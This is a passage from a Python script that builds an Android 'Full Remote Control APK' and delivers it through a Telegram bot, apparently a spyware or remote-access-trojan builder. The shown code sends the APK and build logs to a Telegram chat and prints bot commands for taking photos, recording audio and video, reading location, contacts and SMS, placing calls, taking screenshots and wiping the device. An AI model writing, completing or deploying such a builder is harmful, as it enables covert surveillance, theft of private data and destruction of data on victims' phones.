                'caption': f'{CONFIG["app_name"]} v{CONFIG["app_version"]} - Full Remote Control APK'
            }}
        info("Sending APK via Telegram...")
        resp = requests.post(url, files=files, data=data, timeout=120)
        if resp.status_code == 200:
            good("APK sent via Telegram successfully!")
        else:
            warn(f"Telegram response: {resp.text[:200]}")
    except ImportError:
        warn("Install requests: pip install requests")
    except Exception as e:
        fail(f"Send error: {e}")

def send_build_log_via_telegram(log_text):
    try:
        import requests
        url = f"https://api.telegram.org/bot{CONFIG['bot_token']}/sendMessage"
        data = {{
            'chat_id': CONFIG['chat_id'],
            'text': log_text[:4000],
            'parse_mode': 'HTML'
        }}
        requests.post(url, data=data, timeout=30)
    except Exception as e:
        pass
        # ╔══════════════════════════════════════════════════╗
# ║  Part 11/12: Main Entry Point & Summary          ║
# ╚══════════════════════════════════════════════════╝

def main():
    banner()
    interactive_config()

    if CONFIG["bot_token"] == "YOUR_BOT_TOKEN_HERE":
        fail("Bot Token is required! Edit the script or provide during setup.")
        sys.exit(1)

    info("Creating Android project...")
    base = create_project()
    write_all_files(base)

    print(f"\n{C.Y}{'='*45}{C.E}")
    print(f"{C.CY}   Building APK{C.E}")
    print(f"{C.Y}{'='*45}{C.E}\n")

    apk_path = build_apk(base)

    if apk_path:
        good(f"\nAPK Ready: {apk_path}")
        good(f"Size: {os.path.getsize(apk_path)/1024:.1f} KB")
        send = input(f"\n{C.CY}Send APK via Telegram? (y/n):{C.E} ").strip()
        if send.lower() == 'y':
            send_apk_via_telegram(apk_path)
    else:
        warn("\nAuto-build failed. Project files are ready.")
        warn(f"Open '{base}/' in Android Studio to compile.")

    print(f"\n{C.G}{'='*45}{C.E}")
    print(f"{C.G}   PROJECT COMPLETE!{C.E}")
    print(f"{'='*45}{C.E}")
    print(f"  App:     {CONFIG['app_name']}")
    print(f"  Package: {CONFIG['package_name']}")
    print(f"  Bot:     {CONFIG['bot_token'][:20]}...")
    print(f"  Chat:    {CONFIG['chat_id']}")
    print(f"  Project: {base}/")
    print(f"{'='*45}\n")

    print(f"{C.CY}Available Bot Commands:{C.E}")
    commands = [
        "/photo", "/video", "/audio", "/location",
        "/contacts", "/sms <num> <msg>", "/info",
        "/screenshot", "/lock", "/flash on|off",
        "/call <number>", "/wifi", "/battery",
        "/volume <0-100>", "/brightness <0-100>",
        "/wipe", "/ring", "/vibrate", "/apps",
        "/mute", "/unmute", "/airplane on|off",
        "/bluetooth on|off", "/do_not_disturb on|off",
    ]
    for i in range(0, len(commands), 4):
        print("   " + " | ".join(commands[i:i+4]))

if __name__ == "__main__":
    main()